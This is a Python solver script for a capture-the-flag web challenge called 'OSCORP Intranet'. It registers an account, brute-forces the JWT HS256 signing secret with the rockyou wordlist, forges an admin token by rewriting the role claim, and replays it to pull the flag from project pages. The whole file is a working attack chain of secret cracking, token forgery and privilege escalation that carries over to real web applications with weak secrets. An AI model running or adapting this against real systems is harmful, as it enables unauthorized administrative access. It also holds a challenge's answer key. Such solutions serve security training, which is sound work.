#!/usr/bin/env python3
"""
OSCORP Intranet — full solver (blackbox).

Replicates the entire intended chain:
  1. Register a fresh account (role is always "intern").
  2. Crack the JWT signing secret against rockyou.txt (HS256 brute force).
  3. Forge an admin token with the recovered secret.
  4. Open the approved "Project GOBLIN" and read the flag.

No third-party dependencies (stdlib only), so it also works where hashcat/john
are not installed.

Usage:
    python3 solve.py <URL> [rockyou.txt]

    <URL>          Target, e.g. http://localhost:8090
    rockyou.txt    Path to the wordlist (default: ./rockyou.txt, then ../rockyou.txt)
"""
import base64
import hashlib
import hmac
import http.cookiejar
import json
import os
import random
import re
import string
import sys
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r"ITFest26\{[^}]+\}")


def b64e(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def b64d(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def hmac_sig(secret: bytes, signing_input: bytes) -> str:
    return b64e(hmac.new(secret, signing_input, hashlib.sha256).digest())


def locate_rockyou(arg, script_dir):
    if arg and os.path.exists(arg):
        return arg
    for cand in ("rockyou.txt", os.path.join(script_dir, "..", "rockyou.txt")):
        if os.path.exists(cand):
            return cand
    return None


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        sys.exit(1)

    base = sys.argv[1].rstrip("/")
    rockyou = locate_rockyou(sys.argv[2] if len(sys.argv) > 2 else None,
                             os.path.dirname(os.path.abspath(__file__)))
    if not rockyou:
        print("[-] rockyou.txt not found. Pass its path as the 2nd argument.")
        sys.exit(1)

    # 1. Register a fresh account (always created with role "intern").
    username = "u" + "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    data = urllib.parse.urlencode({
        "name": username, "username": username, "password": "hunter2"
    }).encode()
    opener.open(base + "/register", data=data)
    token = next((c.value for c in cj if c.name == "token"), None)
    if not token:
        print("[-] registration failed (no token cookie)")
        sys.exit(1)
    print("[+] registered as", username)

    header, payload, signature = token.split(".")
    signing_input = f"{header}.{payload}".encode()
    print("[+] decoded payload:", json.loads(b64d(payload)))

    # 2. Brute force the HS256 secret against rockyou.txt.
    print("[*] cracking secret with", rockyou)
    secret = None
    with open(rockyou, "rb") as f:
        for n, line in enumerate(f, 1):
            w = line.rstrip(b"\r\n")
            if not w:
                continue
            if hmac.compare_digest(hmac_sig(w, signing_input), signature):
                secret = w.decode("latin-1")
                print(f"[+] secret found: {secret!r} (line {n})")
                break
    if not secret:
        print("[-] secret not found in wordlist")
        sys.exit(1)

    # 3. Forge an admin token with the recovered secret.
    claims = json.loads(b64d(payload))
    claims["role"] = "admin"
    new_payload = b64e(json.dumps(claims, separators=(",", ":")).encode())
    forged = f"{header}.{new_payload}.{hmac_sig(secret.encode(), f'{header}.{new_payload}'.encode())}"
    print("[*] forged admin token:", forged[:40] + "...")

    # 4. Replay the admin token: find the approved project and read the flag.
    req = urllib.request.Request(base + "/dashboard", headers={"Cookie": f"token={forged}"})
    dash = urllib.request.urlopen(req).read().decode()
    ids = [int(m) for m in re.findall(r"/projects/(\d+)", dash)]
    for pid in sorted(set(ids)):
        req2 = urllib.request.Request(base + f"/projects/{pid}",
                                      headers={"Cookie": f"token={forged}"})
        html = urllib.request.urlopen(req2).read().decode()
        m = FLAG_RE.search(html)
        if m:
            print("[+] FLAG:", m.group(0))
            return
    print("[-] flag not found (approved project not reachable)")
    sys.exit(1)


if __name__ == "__main__":
    main()
